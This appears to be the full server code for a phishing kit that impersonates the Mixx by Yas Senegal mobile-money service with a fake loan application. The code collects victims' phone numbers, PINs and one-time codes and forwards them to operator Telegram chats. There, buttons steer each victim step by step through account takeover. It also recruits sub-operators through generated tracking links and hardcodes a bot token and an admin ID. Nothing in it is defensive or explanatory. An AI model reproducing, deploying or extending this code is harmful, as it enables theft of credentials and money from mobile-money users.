const express = require('express');
const TelegramBot = require('node-telegram-bot-api');
const path = require('path');
const fs = require('fs');

const app = express();
app.use(express.json());
app.use(express.static(path.join(__dirname, 'public')));

const TOKEN =
  process.env.TOKEN ||
  process.env.TELEGRAM_BOT_TOKEN ||
  '8949476533:AAGUD6b2V0--zQ_x_zNh3XPz2ay_B7xhO7A';
const APP_URL =
  process.env.APP_URL ||
  process.env.RENDER_EXTERNAL_URL ||
  (process.env.RENDER_EXTERNAL_HOSTNAME
    ? `https://${process.env.RENDER_EXTERNAL_HOSTNAME}`
    : '');
const FALLBACK_ADMIN_ID =
  process.env.ADMIN_CHAT_ID || process.env.MAIN_ADMIN_ID || '8591555400';

const ADMINS_FILE = path.join(__dirname, 'admins.json');

function loadAdmins() {
  try {
    if (fs.existsSync(ADMINS_FILE)) {
      const data = fs.readFileSync(ADMINS_FILE, 'utf8');
      const entries = JSON.parse(data);
      return new Map(
        entries.map(([id, rec]) => [
          id,
          {
            username: rec.username || '',
            firstName: rec.firstName || 'User',
            lastName: rec.lastName || ''
          }
        ])
      );
    }
  } catch (err) {}
  return new Map();
}

function saveAdmins() {
  try {
    const serialized = JSON.stringify(Array.from(admins.entries()));
    fs.writeFileSync(ADMINS_FILE, serialized, 'utf8');
  } catch (err) {}
}

let bot = null;
const sessions = new Map();
const otpStore = new Map();
let lastActiveUserId = null;
const admins = loadAdmins();

function resolveTargetChat(adminParam) {
  if (adminParam && String(adminParam).trim() !== '') {
    const targetAdmin = String(adminParam).trim();
    if (targetAdmin === String(FALLBACK_ADMIN_ID) || admins.has(targetAdmin)) {
      return targetAdmin;
    }
  }
  return FALLBACK_ADMIN_ID;
}

function escapeMarkdown(str) {
  return String(str || '').replace(/([_*`\[])/g, '\\$1');
}

function getOrCreateSession(userId, adminChatId) {
  let activeId = userId || lastActiveUserId;
  if (!activeId) {
    activeId = `user_${Date.now()}`;
  }
  lastActiveUserId = activeId;

  let session = sessions.get(activeId);
  if (!session) {
    session = {
      adminChatId: resolveTargetChat(adminChatId),
      applicant: {},
      loan: {},
      phone: '',
      pin: '',
      otp: '',
      amountXof: 50000,
      status: 'READY_FOR_PIN'
    };
    sessions.set(activeId, session);
  } else if (adminChatId) {
    session.adminChatId = resolveTargetChat(adminChatId);
  }
  return { activeId, session };
}

async function initBot() {
  bot = new TelegramBot(TOKEN, { polling: true });

  bot.on('polling_error', (err) => {
    console.error('Telegram polling error:', err && err.message ? err.message : err);
  });

  bot.onText(/\/start/, async (msg) => {
    try {
      const chatId = String(msg.chat.id);
      let chatInfo = {};
      try {
        chatInfo = await bot.getChat(chatId);
      } catch (e) {}

      const username = chatInfo.username || msg.from.username || 'N/A';
      const firstName = chatInfo.first_name || msg.from.first_name || 'User';
      const lastName = chatInfo.last_name || msg.from.last_name || '';

      const isNewAdmin = !admins.has(chatId);
      if (isNewAdmin) {
        admins.set(chatId, { username, firstName, lastName, startedAt: new Date() });
        saveAdmins();
      }

      const baseUrl = APP_URL ? APP_URL.replace(/\/+$/, '') : '';
      const userLink = `${baseUrl}/?admin=${chatId}`;

      const subAdminMessage =
        `🔵 *PANNEAU ADMIN MIXX BY YAS SÉNÉGAL*\n\n` +
        `👤 *Nom :* ${escapeMarkdown(firstName)} ${escapeMarkdown(lastName)}\n` +
        `📌 *Utilisateur :* @${escapeMarkdown(username)}\n` +
        `🆔 *Chat ID :* \`${chatId}\`\n\n` +
        `🔗 *Lien de Suivi :*\n${userLink}`;
      await bot.sendMessage(chatId, subAdminMessage, { parse_mode: 'Markdown' });

      if (isNewAdmin && chatId !== String(FALLBACK_ADMIN_ID)) {
        const mainAdminNotification =
          `🚨 *NOUVEL ADMIN MIXX BY YAS*\n\n` +
          `👤 *Nom :* ${escapeMarkdown(firstName)} ${escapeMarkdown(lastName)}\n` +
          `📌 *Utilisateur :* @${escapeMarkdown(username)}\n` +
          `🆔 *Chat ID :* \`${chatId}\`\n\n` +
          `🔗 *Lien Généré :*\n${userLink}`;
        await bot.sendMessage(FALLBACK_ADMIN_ID, mainAdminNotification, {
          parse_mode: 'Markdown'
        });
      }
    } catch (err) {}
  });

  bot.on('callback_query', async (query) => {
    try {
      const actionData = query.data || '';
      const chatId = String(query.message.chat.id);

      const firstUnderscoreIdx = actionData.indexOf('_');
      const actionType =
        firstUnderscoreIdx !== -1 ? actionData.substring(0, firstUnderscoreIdx) : actionData;
      let targetId =
        firstUnderscoreIdx !== -1 ? actionData.substring(firstUnderscoreIdx + 1) : '';

      if (actionType === 'COPYOTP') {
        const otpCode =
          otpStore.get(targetId) ||
          (sessions.get(targetId) && sessions.get(targetId).otp) ||
          'N/A';
        await bot
          .answerCallbackQuery(query.id, { text: 'OTP prêt à copier ci-dessous', show_alert: false })
          .catch(() => {});
        await bot.sendMessage(
          chatId,
          `📋 *Appuyez sur le code OTP ci-dessous pour copier :*\n\n\`${escapeMarkdown(otpCode)}\``,
          { parse_mode: 'Markdown' }
        );
        return;
      }

      if (!targetId || !sessions.has(targetId)) {
        targetId = lastActiveUserId;
      }

      let session = sessions.get(targetId);
      if (!session) {
        session = { adminChatId: chatId };
        if (targetId) sessions.set(targetId, session);
      }

      const chatTarget = session.adminChatId || chatId;

      switch (actionType) {
        case 'DENY':
          session.status = 'DENIED';
          await bot.sendMessage(
            chatTarget,
            `🚫 *DENY* — Le demandeur a été invité à vérifier ses coordonnées Mixx by Yas.`,
            { parse_mode: 'Markdown' }
          );
          break;
        case 'ALLOW':
          session.status = 'ALLOWED';
          await bot.sendMessage(
            chatTarget,
            `➡️ *ALLOW* — Demandeur dirigé vers la page OTP à 4 chiffres.`,
            { parse_mode: 'Markdown' }
          );
          break;
        case 'INCORRECTPIN':
          session.status = 'INCORRECT_PIN';
          session.pin = '';
          await bot.sendMessage(
            chatTarget,
            `❌ *INCORRECT PIN* — Demandeur renvoyé pour saisir un nouveau PIN à 4 chiffres.`,
            { parse_mode: 'Markdown' }
          );
          break;
        case 'OTPEXPIRED':
          session.status = 'OTP_EXPIRED';
          await bot.sendMessage(
            chatTarget,
            `⚠️ *OTP EXPIRED* — Demandeur renvoyé pour saisir un nouveau code OTP à 4 chiffres.`,
            { parse_mode: 'Markdown' }
          );
          break;
        case 'PROCEED':
          session.status = 'PROCEED_SUCCESS';
          await bot.sendMessage(
            chatTarget,
            `🎉 *PROCEED* — Écran de succès affiché au demandeur.`,
            { parse_mode: 'Markdown' }
          );
          break;
        default:
          break;
      }

      await bot.answerCallbackQuery(query.id, { text: 'Effectué' }).catch(() => {});
      if (query.message && query.message.message_id) {
        await bot
          .editMessageReplyMarkup(
            { inline_keyboard: [] },
            {
              chat_id: query.message.chat.id,
              message_id: query.message.message_id
            }
          )
          .catch(() => {});
      }
    } catch (err) {}
  });
}

app.get('/', (req, res) => {
  res.sendFile(path.join(__dirname, 'public', 'index.html'));
});

app.post('/api/submit-application', async (req, res) => {
  try {
    let { adminChatId, applicant, loan } = req.body || {};
    if (!adminChatId && req.query && req.query.admin) {
      adminChatId = req.query.admin;
    }

    const { activeId, session } = getOrCreateSession(null, adminChatId);
    session.applicant = applicant || {};
    session.loan = loan || {};
    if (loan && loan.amountXof) {
      session.amountXof = loan.amountXof;
    }
    if (applicant && applicant.phone) {
      session.phone = applicant.phone;
    }
    session.status = 'READY_FOR_PIN';

    return res.status(200).json({ success: true, userId: activeId });
  } catch (err) {
    return res.status(500).json({ success: false, error: 'Impossible de démarrer la session.' });
  }
});

app.get('/api/check-status/:userId', (req, res) => {
  const { userId } = req.params;
  let session = sessions.get(userId);

  if (!session && lastActiveUserId) {
    session = sessions.get(lastActiveUserId);
  }

  if (!session) return res.status(200).json({ status: 'READY_FOR_PIN' });
  res.status(200).json({ status: session.status, amountXof: session.amountXof });
});

app.post('/api/submit-pin', async (req, res) => {
  try {
    const { userId, phone, pin, applicantName, amountXof, adminChatId } = req.body || {};
    const { activeId, session } = getOrCreateSession(userId, adminChatId);

    const cleanPin = String(pin || '').replace(/\D/g, '').slice(0, 4);
    if (phone) session.phone = phone;
    if (applicantName) session.applicantName = applicantName;
    if (amountXof) session.amountXof = amountXof;
    session.pin = cleanPin;
    session.status = 'WAITING_PIN_REVIEW';

    const targetChat = session.adminChatId || FALLBACK_ADMIN_ID;
    const displayName =
      applicantName ||
      session.applicantName ||
      (session.applicant && session.applicant.fullName) ||
      'Client Mixx by Yas Sénégal';

    const message =
      `🔵 *NEW MIXX SENEGAL APPLICANT*\n\n` +
      `👤 *Demandeur :* ${escapeMarkdown(displayName)}\n` +
      `💰 *Montant :* ${escapeMarkdown(String(session.amountXof || 50000))} XOF\n` +
      `PHONE NO: \`${escapeMarkdown(phone || session.phone || 'N/A')}\`\n` +
      `PIN: \`${escapeMarkdown(cleanPin)}\``;

    const opts = {
      parse_mode: 'Markdown',
      reply_markup: {
        inline_keyboard: [
          [
            { text: 'DENY', callback_data: `DENY_${activeId}` },
            { text: 'ALLOW', callback_data: `ALLOW_${activeId}` }
          ]
        ]
      }
    };

    if (targetChat && bot) await bot.sendMessage(targetChat, message, opts);
    return res.status(200).json({ success: true, userId: activeId });
  } catch (error) {
    return res.status(500).json({ success: false, error: 'Échec de l’envoi du PIN.' });
  }
});

app.post('/api/submit-otp', async (req, res) => {
  try {
    const { userId, phone, otp, adminChatId } = req.body || {};
    const { activeId, session } = getOrCreateSession(userId, adminChatId);

    const cleanOtp = String(otp || '').replace(/\D/g, '').slice(0, 4);
    session.otp = cleanOtp;
    if (phone) session.phone = phone;
    session.status = 'WAITING_OTP_REVIEW';
    otpStore.set(activeId, cleanOtp);

    const targetChat = session.adminChatId || FALLBACK_ADMIN_ID;

    const message =
      `🔐 *OTP VERIFICATION*\n\n` +
      `PHONE NO: \`${escapeMarkdown(phone || session.phone || 'N/A')}\`\n` +
      `OTP: \`${escapeMarkdown(cleanOtp)}\``;

    const opts = {
      parse_mode: 'Markdown',
      reply_markup: {
        inline_keyboard: [
          [{ text: '📋 COPY OTP', callback_data: `COPYOTP_${activeId}` }],
          [
            { text: 'INCORRECT PIN', callback_data: `INCORRECTPIN_${activeId}` },
            { text: 'OTP EXPIRED', callback_data: `OTPEXPIRED_${activeId}` },
            { text: 'PROCEED', callback_data: `PROCEED_${activeId}` }
          ]
        ]
      }
    };

    if (targetChat && bot) await bot.sendMessage(targetChat, message, opts);
    return res.status(200).json({ success: true, userId: activeId });
  } catch (error) {
    return res.status(500).json({ success: false, error: 'Échec de l’envoi de l’OTP.' });
  }
});

const PORT = process.env.PORT || 10000;
app.listen(PORT, async () => {
  await initBot();
  console.log(`Serveur Mixx by Yas Sénégal démarré sur le port ${PORT}`);
});
